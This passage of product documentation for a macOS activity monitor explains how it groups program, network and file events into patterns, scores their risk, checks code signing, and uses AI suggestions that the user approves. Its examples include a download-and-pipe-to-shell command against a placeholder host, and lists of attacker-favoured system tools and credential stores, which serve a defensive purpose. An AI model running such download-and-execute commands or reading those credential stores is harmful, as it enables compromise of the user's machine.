## Features

What Hostwatch does for you, in six groups. Each feature is a short summary. *All the details* under it has every rule and limit.

### Learns what's normal

Hostwatch builds a picture of how your Mac normally behaves, and asks you only about what's new.

#### Patterns: learn normal, surface the strange

Hostwatch learns what your Mac normally does. Similar events become one pattern ("Slack connects to its servers"), so you decide once instead of a thousand times, and anything new stands out.

![The Patterns tab.](../images/site/patterns.webp)

Every event gets a signature, a fingerprint of who did what. Events with the same signature form one pattern. There are three kinds:

- **Process:** one program starting another, like `Microsoft Excel → /usr/bin/osascript`.
- **Connection:** a program reaching a host and port, like `Slack → TCP internet:443`.
- **File:** a program reading or writing a folder or file, like `rg → r ~/todo.txt`.

::: details

Hostwatch learns what your Mac normally does. Similar events become one pattern ("Slack connects to its servers"),
so you decide once instead of a thousand times, and anything new stands out.

Every event gets a **signature**: a fingerprint of *who did what*. Events with the same signature are grouped into
one **pattern**. There are three kinds:

| Kind | Signature | Example |
|------|-----------|---------|
| process | parent program → executable | `Microsoft Excel → /usr/bin/osascript` |
| connection | process → proto, host bucket, port | `Slack → TCP internet:443`, `curl → TCP 45.33.*.*:8081` |
| file | process → mode, folder or file | `rg → r ~/Documents/work/src/*`, `rg → r ~/todo.txt`, `agent → r ~/.ssh/*  [SSH keys]`, `mds → r *  [ordinary files]` |

:::

#### What a pattern names

A pattern names enough to tell one activity from another, and no more. Parts that vary are removed, so similar events really match.

- **Who is behind it:** for node, python, shells, git and curl, the pattern also names the app or AI agent, like `zsh via Claude Code → /bin/cat`.
- **Only when proven:** Hostwatch names who only when the kernel's reports prove it. Otherwise it names nobody.
- **Varying parts:** your home folder becomes `~`. Temp folders, IDs and version numbers become placeholders.
- **Less noise:** reads by macOS's own programs, random temp names, a tool's reads inside one git project and Homebrew formulas each become one pattern.

Writes, sensitive places and shells stay specific. Tools attackers use, like `curl` and `osascript`, keep one pattern each, with their arguments.

::: details

A pattern names enough to tell one activity from another, and no more.

**Who did it, for tools and interpreters.** Some programs say little alone: node, python, bash and other shells, git,
curl. Their patterns also name the app or AI agent behind them: `node via Cursor → r ~/proj/.git/*`,
`zsh via Claude Code → /bin/cat`. A Safe for one says nothing about the other.

Who is only named when it's proven from what the kernel reports. An AI agent above the process is recognised by its
code signature (Claude Code). Otherwise, when every process up to launchd is known and none of them looks like an
agent, it is the app macOS holds responsible for the process. Anything not proven (a link not seen, an agent that
runs as a script like Codex) names nobody.

Decisions made before patterns named who carry over. Each new one starts with the decision its pattern had, and your
rules that don't name who still match the program from anyone. Apps keep their plain patterns.

**Normalization** removes the parts that vary, so similar events really match. Your home folder becomes `~`.
`$TMPDIR`, UUIDs, hex IDs and version numbers become placeholders, in executable names too
(`claude/versions/#.#.#`).

**Fewer patterns where the detail says nothing:**

- **macOS's own programs:** what a program on the sealed system volume reads is one pattern for that program,
  `r *  [ordinary files]`. Which of thousands of system files `mds` or XProtect read says nothing, and nothing can
  change those programs. Kept specific: their writes, sensitive places (SSH keys, keychains, cookies, browser
  logins…), and shells, interpreters and command-line tools in `/bin` and `/usr/bin` (`cat`, `python3`, `zsh`),
  which read whatever a script tells them to.
- **Random temp names:** a file or folder in `/tmp` or `$TMPDIR` named like a temp file (a name, then random letters
  and digits: `zshVJbGMW`, `hostwatch.29Cjgb`) is one pattern per name: `r /tmp/zsh*`.
- **Projects:** what a tool reads inside a git project (the folder with its `.git`) is one pattern per project
  and program: `rg → r ~/Documents/git/devops/**`. Writes stay per folder, as do reads by shells and interpreters
  (`cat`, `python3`), and a project so near the root that its pattern would cover a whole area (never `r ~/**`).
- **Scratch trees:** a tree in `/tmp` or `$TMPDIR` is one pattern per tree: `r /tmp/site-shot/**`.
- **Homebrew:** reads inside a formula's tree are one pattern per formula, interpreters included:
  `Python → r /opt/homebrew/Cellar/awscli/**`.
- **Plain tools:** a shell or interpreter starting macOS's plain tools (`awk`, `cut`, `ls`, `du`…) is one pattern
  per folder: `zsh → /usr/bin/*  (plain tools)`. Tools attackers use (`curl`, `osascript`, `security`,
  `launchctl`, `defaults`…) and admin tools (`sudo`, `chown`, `diskutil`…) keep one pattern each, with their
  arguments.
- **Calm command lines:** a shell's command line made only of read-only programs and verbs is one pattern per shape.
  `zsh -c ‹kubectl get …›` covers every `kubectl get crd …`, and `sh -c ‹printf ; gcc …›` a build's compile lines.
  Anything that could hide something keeps its full text: a substitution, a redirection to a file, a background
  `&`, a download, a pipe into a shell, `kubectl exec`, `git push`, `find -exec`. So does python's inline code, and
  a launch that is already high risk (ADR 0026).
- **Local ports:** a connection on this Mac or your network to an ordinary port (1024 to 49151) is one pattern per
  program: `Python → TCP lan:registered`. Databases, remote desktop and screen sharing, Docker and Kubernetes
  control and proxies keep their number. A program sweeping ports is a story instead (see Stories).
- **After an update:** if a new version writes some patterns differently, the first launch moves them, and your
  decisions move with them. A decision moves only when every one under the new pattern was Safe, so a Block never
  turns into an Allow. *Patterns ▸ Rules* then says what happened (*After the update: 967 patterns grouped into
  fewer, and 18 of your decisions moved with them, unchanged.*), with *Show* for the patterns, until you choose
  *OK*.

:::

#### Status and risk of a pattern

Each pattern has a status, **New / Safe / Suspicious / Dangerous**, and a risk level. Together they decide what waits for you and what Hostwatch handles by itself.

Hostwatch records who set the status (you, Claude, auto or baseline) and a short reason. Risk is computed locally, only from what is in the pattern.

- **Routine:** marked Safe automatically, never sent to Claude, never highlighted as new. Think system file reads, scratch writes, loopback traffic, an app's own data.
- **High, shown with a 🔥:** a sensitive place touched by a program that doesn't own it, autostart writes, programs running from temp or Downloads, apps starting shells.
- **Normal:** everything else.

Most patterns turn out routine, so only a small share ever waits for you.

::: details

Each pattern has a status: **New / Safe / Suspicious / Dangerous**. It also records who set it (you,
Claude, auto or baseline) and a short reason.

**Risk.** Each new pattern gets a local risk level, computed only from what is in the pattern. Some terms used below:
an *interpreter* or *shell* runs other code (python, bash, node…), and a *LOLBin* is a built-in system tool that
can also be misused (`curl`, `osascript`…).

- **routine:** auto-marked **Safe** (source `auto`). It is never sent to Claude and never highlighted as NEW.
  Routine covers:
  - reads of system, app, cache and container files
  - scratch writes (temp, caches, containers, prefs)
  - anything done by binaries on the sealed system volume, except LOLBins like `curl` and `osascript`
  - launchd/xpcproxy starting system services (one pattern)
  - loopback traffic
  - an app touching its own data.
- **high**, shown with a 🔥:
  - access to a sensitive place by a non-owner
  - persistence writes
  - executables running from temp/Downloads/`/Users/Shared`/volumes
  - GUI apps spawning shells/interpreters/LOLBins
  - LOLBins talking to public IPs on unusual ports.
- **normal:** everything else.

Most patterns turn out routine, so only a small share ever waits for you.

:::

#### Seeing and reading patterns

The HUD, Events and the Patterns tab all show patterns. This is where you read them and decide.

- **Show filter:** *View ▸ Show* picks *All Activity*, *Only New (not reviewed)* or *Only Important* for all three at once.
- **First sighting:** the event that first shows a pattern is tagged ✦ in Events and **FIRST** in the HUD.
- **Group:** *By Process* by default, one row per program with its patterns under it. *By AI Session* groups by coding-agent session.
- **Inspector:** the sidebar button at the right of the toolbar shows the pattern in plain words, who decided it, and Safe / Suspicious / Dangerous buttons.

Right-click to mark one or many patterns. Double-click a row to ask the AI. *Needs You* in the sidebar lists what waits for you.

::: details

How the HUD, Events and the Patterns tab show patterns, and what you can do with them there.

- **Show filter:** one setting that decides what the HUD, Events and Patterns show, all together. It is the same
  control on the Events and Patterns tabs and in the menu (*View ▸ Show*). The choices:
  - *All Activity*.
  - *Only New (not reviewed)*: unclassified, plus Suspicious/Dangerous decided only by an AI or the baseline.
  - *Only Important*: flagged plus new high-risk.
- **First sighting:** the event that first shows a pattern is tagged ✦ (Events) or **FIRST** (HUD). The *New*
  status means the pattern isn't decided yet.
- **Row colours:** flagged rows get a red or orange stripe, safe rows a green one.
- **Columns:** drag a header edge to resize a column, drag a header to reorder, click it to sort and again to
  reverse. Each table remembers its sort. Widths are not remembered between launches.
  - Events show Time · Kind · Status · Process · PID · PPID · Detail.
  - Patterns show Status (🔥 = high-risk) · Kind · Process · Pattern · Decided By · Signer · Reason · Count ·
    First Seen · Last Seen.
- **Ask the AI:** double-click a row to ask the AI (the engine you picked).
- **Searching and marking:** Patterns can be searched and multi-selected. Right-click to mark one or many
  patterns, or **Mark All … From This Process** as a whole-process rule.
- **Decided By** column: *You*, *Rule: …*, *Baseline: Slack (…)*, *AI (on-device)* / *AI (Claude)*, *AI suggests
  Safe* (waiting for you), *Automatic (routine)* or *New*. *Needs You* in the sidebar lists what waits for you.

**Group** is the same control as on Events: *No Groups*, *By Process* or *By AI Session*. It is *By Process* by
default: one row per program (by name), with its patterns under it. *By AI Session* groups them by the coding-agent
session that produced them instead, see [AI sessions](#ai-sessions-what-claude-code-did). The program's row shows:

- the most serious status and risk among its patterns
- how many are New
- the kinds of activity
- the total count and first/last seen.

A program with one pattern stays a plain row. Marking, deleting or asking about a program's row acts on all its
listed patterns. Right-click it for *Show Only* that program.

**Reading a pattern.** The Pattern column wraps (up to three lines), and hovering it says what it means in plain
words (*reads anything under ~/Documents/work*). The **inspector** has the selected pattern in full. It is the
sidebar button at the right of the toolbar, shown by default. It shows:

- the plain words, and the pattern and program as selectable text
- who decided it and why, and the AI's suggestion
- count and exact first/last times, and the last example it was seen in
- the program's signature
- Safe / Suspicious / Dangerous buttons

With several rows selected it marks them all. Clicking the selected row again deselects it (Escape clears the
selection), and an empty list says why.

**More in the Patterns tab:**

- Status tally chips at the top.
- Right-click **Copy Pattern**, **Copy Program Name(s)**, **Ask AI About This Pattern…**, **Delete Pattern** /
  **Delete Selected Patterns**.
- The toolbar's **Delete All N Patterns** starts over (asks first).

:::

#### One-offs

A one-off is a pattern seen only once, like a command typed once or a one-time connection. It is recorded like any other, so detection works the first time.

It counts as a one-off only when it is not high risk, not Suspicious or Dangerous, and not decided by you or your rules.

- **Hidden by default:** the Patterns tab shows it only when **Seen Once** is on. Search still finds it.
- **Removed after 7 days:** if it hasn't happened again for 7 days and is undecided or routine, tidying removes it.
- **If it comes back:** it's simply new again.

::: details

A one-off is a pattern seen only once that is not high risk, not Suspicious or Dangerous, and not
decided by you or your rules. Examples: a command typed once, a one-time connection. It is recorded like any other,
so detection works the first time.

- **Hidden by default:** the Patterns tab hides it unless **Seen Once** is on. Search and scoped lists find it anyway.
- **Removed after 7 days:** tidying removes it when it hasn't happened again for 7 days, if it's undecided or Safe
  only automatically (routine), unless an open story uses it. Ones an AI or the baseline decided stay.
- **If it comes back:** it's simply new again.

:::

#### AI suggests, you decide

An AI can propose a status for New patterns, but you stay in charge. Nothing changes until you accept a suggestion.

- **Asking:** *Ask AI for Suggestions* (*Patterns ▸ Needs You*) sends up to 40 New patterns to the on-device model or Claude. Claude costs about $0.03.
- **Accepting:** each verdict is stored as a suggestion on the pattern. Click **Accept** to apply it.
- **Automatic:** *Settings ▸ AI* can suggest for new patterns every 90 s, and accept suggestions without asking, except for high-risk patterns.
- **Classify with AI:** in the Events and Patterns toolbars, it handles every New pattern no AI has seen, in batches of 40.
- **Limits:** no AI overrides your decision, suggests Safe for a high-risk pattern, or trusts shells and interpreters like python, bash or curl.

::: details

An AI can propose a status for New patterns, but you stay in charge.


- **Asking:** *Ask AI for Suggestions* (Patterns ▸ Needs You) sends up to 40 New patterns (high-risk first, then most
  recent), with code-signing facts, to the on-device model and/or Claude. For Claude that's one call, about 8 s and
  $0.03.
- **Suggestions only:** each verdict is stored as a **suggestion** on the pattern. Nothing changes until you
  **Accept** it.
- **Automatic suggestions:** *Suggest for new patterns automatically* (Settings ▸ AI) repeats this every 90 s for
  patterns older than a minute.
- **Automatic accept:** *Accept AI suggestions without asking* applies them by themselves, except for high-risk
  patterns.
- **Classify with AI** (Events and Patterns toolbars) does it for every New pattern that no AI has looked at. It
  works in batches of 40, high-risk first, with a progress bar and Cancel. The popover shows the count, the engine
  and the rough cost (on-device free, Claude about $0.03 per batch). It also lets you choose whether to **apply the
  verdicts** or **keep them as suggestions**. A failing Claude (offline, not installed) stops the run.
- **Limits:** no AI overrides a decision you made or suggests Safe for a high-risk pattern. No AI trusts an
  interpreter, shell or similar tool (python, bash, node, curl, osascript…), because they run whatever they're told.
- **Ask AI:** a single **Ask AI** verdict also becomes a suggestion for that event's pattern.

:::

#### Combining patterns

You can merge several similar patterns into one, so you decide about them together.

1. Select two or more patterns of one kind in Patterns.
2. Right-click (or *Mark Selected*) ▸ *Combine… into One Pattern*.
3. Check the proposed shared pattern, with `*` where they differ, and edit it if needed.

The combined pattern must cover every chosen pattern and stay specific. Counts add up and the most serious status wins. New activity it matches joins it. *Separate Combined Pattern* undoes it.

::: details

You can merge several similar patterns into one, so you decide about them together.


1. Select two or more patterns of one kind in Patterns.
2. Right-click (or *Mark Selected*) ▸ *Combine… into One Pattern*.
3. A sheet proposes the shared pattern: their common shape, token by token, with `*` where they differ
   (`r ~/Documents/work/alpha/*` + `…/beta/*` → `r ~/Documents/work/*/*`). You can edit the program and the pattern.

The combined pattern must cover every chosen pattern and stay specific (the general rule below, bare wildcards
refused). What happens next:

- **Merging:** every existing pattern it covers is merged too. Counts add up, and first and last seen span them.
- **Status:** the most serious status wins (Dangerous, then Suspicious, and New when Safe and New are mixed).
- **New activity:** from then on, activity whose own pattern it matches joins it instead of creating a new one.
  Rows already on screen follow it.
- **Undo:** *Separate Combined Pattern* undoes it. New activity makes its own patterns again.

:::

#### No pattern covers a whole area

The general rule, for every program: no pattern covers a whole area. So a single Safe can never approve your whole home folder or all of `/tmp`.

- **Wildcard depth:** a wildcard needs at least 2 folders below home (`~/Documents/work/*`) or 3 elsewhere.
- **Shallow files:** a file in a shallower folder is its own pattern, like `r ~/todo.txt`.
- **Never allowed:** `r ~/*`, `r ~/Documents/**` or `r /tmp/*`. *Mark All … From This Process ▸ Safe* is always greyed out.

Suspicious or Dangerous for a whole program still work. Sensitive places like SSH keys and keychains are tagged `[label]`. Autostart locations are tagged `[persistence]`, an app's own folder `[own data]`.

::: details

The general rule, for every program: no pattern covers a whole area.

In file patterns, `r` is the
mode (read).

- **Wildcard depth:** a wildcard needs at least 2 folders below home (`~/Documents/work/*`) or 3 elsewhere
  (`/Users/Shared/tools/*`).
- **Shallow files:** a file in a shallower folder is its own pattern (`r ~/todo.txt`, `r ~/Documents/a.pdf`,
  `r /tmp/x.log`, `r /usr/bin/ls`).
- **Deep trees:** patterns name the file's folder. For apps, trees deeper than 4 folders below home (5 elsewhere) end
  in `/**` there (`~/Projects/app/node_modules/a/**`). Interpreters and shells always get the exact folder.
- **Never allowed:** `r *`, `r ~/*`, `r ~/Documents/**`, `r /*`, `r /tmp/*` or `r /Users/**` never exist and can't
  be a learned Safe rule. *Mark All … From This Process ▸ Safe* is always greyed out. Suspicious or Dangerous for a whole
  program still work.

Labelled places:

- **sensitive places**, for any access: SSH/GPG keys, cloud and registry credentials, keychains, TCC, cookies,
  Safari/Mail/Messages data, browser credential stores, local accounts, sudoers. These are tagged `[label]`.
- **autostart locations**, for writes only: LaunchAgents/Daemons, cron/at/periodic, login items and shell rc files.
  These are tagged `[persistence]`.
- **an app's own data folder**: `~/Library/Application Support/<App>` or `~/.<app>`, when the name matches the
  actor. These are tagged `[own data]`.

**Connections:**

- Public IPs on web ports (80/443/53/853/123) become `internet`. Other ports keep the /16.
- Loopback, LAN, link-local, CGNAT and multicast are named.
- Ports ≥ 49152 become `ephemeral`.

:::

#### Interpreters and tools

Interpreters and tools like perl, python, bash, curl and osascript run whatever they're told. So Hostwatch watches them more closely than other programs.

- **What was run:** a launch names the script, the code after `-c` or `-e`, or the arguments, not just the program. For example `sh -c ‹curl -s https://x/p | sh›`.
- **Where it went:** network patterns name the exact domain or address, never just "internet". File patterns name the exact folder.
- **No wholesale trust:** a learned Safe rule that covers them broadly is refused. The baseline never trusts them, not even macOS's own `/bin/bash`.

::: details

Interpreters and tools get extra care, because they run whatever they're told.

- **Launches name what was run:** launches of interpreters and tools (perl, python, bash, ditto, curl, osascript…)
  name what was run, not just the program.
  - For an interpreter, the script: `bash → /usr/bin/perl ~/bin/build.pl`.
  - For `-c`/`-e`, the code, first 80 characters: `sh -c ‹curl -s https://x/p | sh›`.
  - Otherwise the arguments, with paths and numbers normalised, up to ~120 characters:
    `ditto -x -k ~/Downloads/app.zip ~/Downloads`.
  - A bare program run alone stays as it is.
- **Network and files:** for interpreters and shells, network patterns name the destination's domain
  (`TCP pythonhosted.org:443`) or address, never `internet`. File patterns use the exact folder even in deep trees.
- **No wholesale trust:** a learned Safe rule that covers them broadly is refused. The baseline never trusts them,
  macOS's own `/bin/bash` or `/usr/bin/python3` included.

:::

#### Built-in safe patterns

Some of macOS's own behaviour is the same on every Mac. Hostwatch decides it as routine out of the box, so you never get asked about it.

Examples are any program reading `~/.CFUserTextEncoding`, Apple's temp clean-up script, and a screenshot you took.

Only exact patterns count. When a parent program is named, it must be the real one on the sealed, read-only system volume. A copy elsewhere doesn't count, and a swapped binary is still high risk.

Your own developer activity, such as scripts, hooks or `kubectl`, isn't built in. Mark it, combine it or let rules learn it.

::: details

Some of macOS's own behaviour is the same on every Mac, so it is decided as routine out of the box.

- any program *reading* `~/.CFUserTextEncoding` (CoreFoundation's text-encoding preference)
- `/usr/sbin/networksetup` running `/bin/sh -c ‹/bin/cp …/SystemConfiguration/preferences.plist …›` (its settings
  backup)
- `sh`/`bash /usr/libexec/tmp_cleaner` (Apple's temp clean-up script)
- SystemUIServer running `screencapture …com.apple.screenshot.launcher…` (a screenshot you took).

Only exact patterns count. When a parent is named, it must be that program on the sealed, read-only system volume.
A copy elsewhere, or the same command from another program, doesn't count. Signing still applies (a swapped binary
is high-risk), and stories ignore automatic decisions.

Your own developer activity (scripts, hooks, `kubectl`, `codesign`…) isn't universal, so it's not built in. Mark
it, combine it or let rules learn it.

:::

#### Code signing and risk

Code signing refines the risk level of a pattern. Hostwatch checks who signed the program that acts, so trusted software stays quiet and tampered or downloaded code stands out.

- **High risk:** unsigned or ad-hoc code that is quarantined or runs from a download or temp folder, a modified binary, or a binary whose signer changed.
- **Routine:** Apple or a trusted developer doing non-sensitive things.
- **Trusted developers:** at first, the developers of the signed apps already in `/Applications`. Right-click a pattern ▸ *Trust Developer “…”* to add one, or use *Stop Trusting*.
- **Homebrew tools:** signing can't vouch for what Homebrew builds, so tools like `git` are judged by their path, and you decide their patterns.

::: details

Code signing refines the risk level. It looks only at the binary the pattern names (what runs, or what acts).

Each binary is inspected once per version: signed or not, ad-hoc, Apple, Team ID, organisation, CDHash, quarantine
flag. Its signature is fully validated in the background, and checked again when the file changes.

- **Unsigned or ad-hoc code that is quarantined or runs from a download/temp folder** → high. Unsigned code
  elsewhere (Homebrew, your builds, bundled runtimes) is left to the path rules.
- **Apple or a trusted developer** doing non-sensitive things → routine. Sensitive places, autostart writes and
  spawning shells/LOLBins keep their rules.
- **Signature no longer matches the binary** (modified) → high.
- **Binary replaced:** a known path whose signer changes in a way an update wouldn't explain → high, plus a Stories
  stage. That means signed → unsigned/ad-hoc, Apple → non-Apple, or a different Team ID.
- **Trusted developers** start as the Team IDs of the signed, non-quarantined apps already in `/Applications` (your
  baseline). New vendors stay untrusted until you right-click a pattern → **Trust Developer “…”**. Remove one with
  **Stop Trusting**. Patterns are re-scored right away. Facts are saved in
  `~/Library/Application Support/Hostwatch/signing.json`.
- **Homebrew tools:** Homebrew ad-hoc-signs what it builds, so signing can't vouch for `git`, `kubectl`, `fish`….
  Instead, Hostwatch checks where a tool came from (ADR 0025):
  - **What makes it genuine:** the tool comes from a homebrew/core bottle, its install receipt says so, and it hasn't
    changed since it was installed.
  - **What that trusts:** only its own files, such as Go's module cache or helm's cache folder, and its reads in your
    projects. They become one rule per formula, *helm (Homebrew)*, which you approve once in Needs You and which learns for
    a week like any app's rule.
  - **What stays yours:** what starts a Homebrew tool, where it connects, and anything sensitive it touches. Malware
    calls installed tools for its own ends, so what calls the tool is the sign that matters. Tools that run any code
    (shells, interpreters, curl and the like) are never trusted this way. Neither are third-party taps or formulas
    built from source.
  - **A changed binary:** if a Homebrew binary's code changes without an update, that counts as a swap, and what was
    trusted reopens.
- **An upgraded tool** is judged at its new version: `brew upgrade` deletes the old folder, the pattern stays.

:::

#### Tidying patterns

Hostwatch tidies routine noise, 30 seconds after launch and then daily. This keeps the pattern list short without touching anything that matters.

It only touches routine Safe patterns, the ones decided automatically as ordinary, like system reads, caches and scratch writes.

- **Removes old ones:** a routine Safe pattern not seen for 30 days is removed. It comes back if it happens again.
- **Folds look-alikes:** three or more patterns of one program that differ only in random parts become one combined pattern.

Nothing New, reopened or decided by you, a rule, the baseline or an AI is touched. The Patterns footer shows the last result.

::: details

Hostwatch tidies routine noise only, 30 seconds after launch and then daily.

Routine Safe patterns are
the ones decided automatically as ordinary: system reads, caches, scratch writes. Tidying does two things:

- **Removes old ones:** routine Safe patterns not seen for 30 days are removed. They come back if they happen again.
- **Folds look-alikes:** routine Safe patterns of one program that differ only in random parts (`cache-aB#dE#`,
  `<hex>`, `<uuid>`, a long mixed-case code) are folded into one combined pattern, marked automatic. A fold needs at
  least 3 patterns, must pass the general rule and may cover nothing but routine Safe patterns.

Nothing New, reopened or decided by you, a rule, the baseline or an AI is touched. If activity that joins a fold
later isn't routine, the fold goes back to New. The Patterns footer shows the last result.

**Where patterns are saved:** `~/Library/Application Support/Hostwatch/signatures-v2.json`, plus a journal of recent
changes (`signatures-v2.journal`).

:::

#### Baseline: the learning day

On the first launch, Hostwatch spends a day learning what is normal on your Mac, so it doesn't ask you about everything.

It learns in waves at 5, 15 and 60 minutes, then every hour. The menu bar icon shows how long is left. In *Settings ▸ Detection* you can make it 3 or 7 days, *Extend by a Day*, *End Now* or *Learn This Mac Again*.

Programs signed by Apple or by the developer of an installed app are trusted, with one narrow rule per app. Unsigned, quarantined or downloaded programs wait for you in Needs You, so malware can't sneak into the baseline.

> [!NOTE]
> Shells, interpreters, your sensitive files and high-risk patterns are never learned. They wait for your own decision.

Use *Update Baseline* to add rules for apps installed later.

::: details

On the first launch, Hostwatch spends a day learning what is normal on your Mac, so it doesn't ask you about
everything.

It learns in **waves at 5, 15 and 60 minutes, then every hour** until the day is over. *Settings ▸
Detection ▸ Learning day* makes it 3 or 7 days, *Extend by a Day* adds one, *End Now* finishes it, and *Learn This Mac
Again* starts it over. The menu bar icon shows how long is left.

During the learning day, what other signed programs do **again and again** goes to the on-device AI. Again and again
means at least three times, over at least an hour. The AI's sure *Safe* is applied and recorded as its decision
("learned during the learning day"). One-offs aren't typical, so they wait. After the learning day, the AI's answers
are suggestions again.

> [!NOTE]
> Shells, interpreters, your sensitive files and high-risk patterns are never learned, not even during the learning
> day. They wait for your own decision.

Each wave sorts the New patterns seen so far into these groups:

- **Trusted:** marked Safe, with source "baseline". This needs all of the following:
  - normal risk
  - the acting program is signed by Apple or by the developer of an installed app. For a launch, the launched program
    must be too
  - a valid signature, and not quarantined
  - not in Downloads, temp, Shared or a volume
  - not touching a sensitive place (login items, credentials, mail, messages).
- **Exception for macOS system services:** daemons and agents on the sealed system volume may touch sensitive places.
  Indexing, sync and malware scanning is their job. This doesn't include command-line tools like `cat`, `sqlite3` or a
  shell.
- **On-device model:** for programs that are signed, but whose developer isn't trusted yet. This is never Claude. Its
  verdicts are suggestions in Needs You, and it never suggests Safe for high risk.
- **Needs You:** these stay New. This covers high risk, unsigned or ad-hoc programs, quarantined ones, Downloads or
  temp, sensitive places, or a program that is gone. Malware already on the Mac lands here, so the baseline can't be
  poisoned.
- **Never trusted or listed:** Hostwatch's own activity, and interpreters and shells (macOS's own included). They stay
  New.

**Baseline rules** appear in Patterns ▸ Rules. They are narrow:

- **One per app and its signer,** for example *Slack · Slack Technologies*. It includes the app's helpers, and the
  signer must match.
- **One macOS system rule.**

A rule keeps trusting that app's **future** normal-risk patterns, checked every 30 s.

After learning, a new app isn't added by itself. Use **Update Baseline** (Patterns ▸ Rules or Settings ▸ Detection) to
sort New patterns again and add rules for trusted apps among them. It is local and uses code signatures only, no AI.

- **Pause** a rule: its patterns go back to New and it stops applying. The rule is kept, so Update Baseline won't
  recreate it.
- **Delete** a rule: the same as Pause, and the rule is removed.
- **Remove all:** *⋯ ▸ Remove All Baseline Rules* removes every baseline rule.
- **Decided isn't forever.** A Safe pattern is **reopened** when something about it changes, whoever decided it (you
  included). Reopened means back to New and listed first in Needs You as *Reopened: …*. This happens when:
  - one of its steps is part of a story that fires (*part of a story: Slack → sh → curl*)
  - its program contacts known malware infrastructure or is a known malware file. This reopens every Safe pattern of
    that program
  - it becomes high-risk: the binary was swapped or modified, is quarantined or runs from a download/temp folder.

  A reopened pattern is never decided again by a baseline rule, a learned rule, *Accept AI suggestions without asking*
  or *Classify with AI*. Only your own decision (Mark, Trust, Accept) closes it. Decided By shows *Reopened*.
- **Low weight:** your markings and learned rules win over baseline rules. Stories ignore baseline trust: they count
  only your decisions and learned rules, so a chain still alerts.
- **Needs You** has one row per app with all its reasons. An example for an app installed after learning:
  *signed by Zoom (trusted developer, no rule yet)*.
  - **Trust** marks its patterns Safe, as your decision. For a signed app it also adds a baseline rule marked
    *Trusted by you*. That rule also covers the app's own sensitive places, but never high-risk, unsigned or
    downloaded ones. Unsigned or ad-hoc programs are trusted pattern by pattern, with no rule.
  - **Interpreters and shells aren't listed** (python, node, ruby, bash, osascript…). They run any script they're
    given, so trusting them would trust a virus's script too. Their patterns stay New, visible in Patterns, and
    stories keep watching them.
  - **Dismiss** hides the row. Its patterns stay New and aren't listed again.
  - **See the patterns:** click *N patterns ›* to list them in the row.
  - **More actions:** *⋯* ▸ **Mark Suspicious**, or **Show in Patterns**. Show in Patterns opens exactly those
    patterns, and a removable chip replaces the Show filter.
- **Fewer decisions for you:**
  - **macOS itself is always trusted.** Apple tools on the sealed system volume fall under the one *macOS system*
    rule, made by itself, from the first minute. This also applies when a trusted app starts them, such as Cursor
    running `/bin/rm`.
  - **New apps from developers you trust get a rule by themselves.** The setting is *Settings ▸ Detection ▸ Trust new
    apps from developers you trust*, on. These rules are marked *Automatic*. A rule you delete isn't made
    again by itself, though Update Baseline still can.
  - **A rule trusts only what its app normally does.** In its first week, it learns the app's kinds of behaviour
    (`launches node`, `connects to the web`, `reads ~/Documents`, `writes its own data`…). After that, a pattern of a
    new kind isn't trusted and comes to Needs You as *new for Slack: writes ~/Movies*. macOS's own rule doesn't learn
    this.
  - **Needs You lists only what's active.** A pattern not seen for 7 days leaves it. It stays New in Patterns and
    comes back if it happens again.
  - **Homebrew tools share one row, and so do programs built in one place:** *Built in ProcessHUD* for a project's
    build output, *Go builds*, *Built by Claude Code in a temporary folder*. Grouping isn't trust. Each pattern keeps
    its own reason and your own decision, since a build is only as safe as its source.
  - **Reasons say what's true:** *no longer on this Mac* for a program that's gone, and *started by X* when an Apple
    tool is listed because of the program that started it.
  - **Recent automatic trust:** Patterns ▸ Rules shows *Trusted automatically in the last 24 hours: N new patterns
    (Docker 12, …)* with Show.

:::

#### Patterns and Protection tabs

The *Patterns* tab holds every pattern, what waits for you, the rules that decide for you and what's already decided. The *Protection* tab shows what protection does with those decisions.

Every pattern is decided by you, a rule, or an AI suggestion you accepted, in that order of authority. The *Patterns* sidebar holds:

- **All Patterns:** the full table.
- **Needs You:** new patterns, one row per app, plus AI suggestions and Claude's rule proposals. Its count shows on the tab badge.
- **Rules:** baseline rules and learned rules, each read as a plain sentence.
- **Decisions:** who decided which patterns, by app, with *Undo* for yours and the AI's.

Every row has *N patterns ›* to list its patterns in place.

::: details

The *Patterns* tab is everything about patterns: the table of all of them, what's waiting for you, the rules that
decide for you, and everything you've already decided. The *Protection* tab is what protection does with those
decisions.

Every pattern is decided by **you**, a **rule** (learned or baseline), or an **AI suggestion** you accepted. That is
also the order of authority: you come first. Both tabs have a sidebar. *Patterns* holds All Patterns (the table),
Needs You, Rules and Decisions, and its tab badge counts what waits in Needs You. *Protection* holds Overview,
Protected Files and Folders, Network Firewall and Found (see Launch and file protection). Only Needs You and Found
carry a badge, because only they wait for you.

- **Needs You:** what waits for your decision, updated live. Interpreters, shells and Hostwatch itself aren't
  listed. It shows:
  - New patterns, one row per app with its reasons.
  - The AI's suggestions (*AI suggests: Safe ×3 · on-device AI*) with **Accept**, **Trust**, **Dismiss** and *⋯*
    (Show in Patterns, Mark Suspicious).
  - Claude's rule proposals, with **Approve** / **Reject**.
- **Rules:** baseline rules (code signatures, no AI: **Update Baseline**) and learned rules (**Suggest Rules…**).
- **Decisions:** who decided which patterns, by app. The groups are *Patterns AI decided*, *Patterns you decided*
  (one by one, each covers only itself), *…decided by learned rules* and *…decided by baseline rules*. AI and your
  decisions each have **Undo** (back to New).
- **In plain words:** every learned rule and proposal reads as a sentence: *who* does *what* → *what happens*,
  e.g. **git** reads anything under ~/Documents/MyApp → **Safe: decided for you, never asked about, left out
  of Stories**. A proposal also lists *If you approve*: how many New patterns change now, that future matches are
  decided without asking, and how many of your decisions it agrees with. *Details* shows the exact match (kind ·
  program → pattern). A baseline rule says what it trusts: the kinds of behaviour the app showed in its first week,
  as long as its signature matches.
- **N patterns ›:** every row (needs-you apps, baseline and learned rules, decided groups) has *N patterns ›*. Click
  it to list those patterns in place: high risk first, up to 40, with *Open in Patterns* for all of them.

:::

#### Rules learned from your decisions

Mark a few patterns yourself and Claude suggests rules that decide similar ones for you. Each rule is checked against your own decisions, and nothing changes until you approve it.

1. Mark a few patterns yourself.
2. Click *Suggest Rules…* in *Patterns ▸ Rules ▸ Learned rules*.
3. Review the proposals. *Approve* applies a rule, *Reject* drops it.

Claude sends back up to 8 rules. Your Mac refuses any that conflict with your decisions or are too general. Only your own decisions are sent, with secrets masked, and Claude's own verdicts are left out. This needs Claude, so it's off when the engine is *Apple On-Device*.

A rule's verdict counts as yours. Each rule keeps checking itself and pauses if it starts to contradict your decisions.

::: details

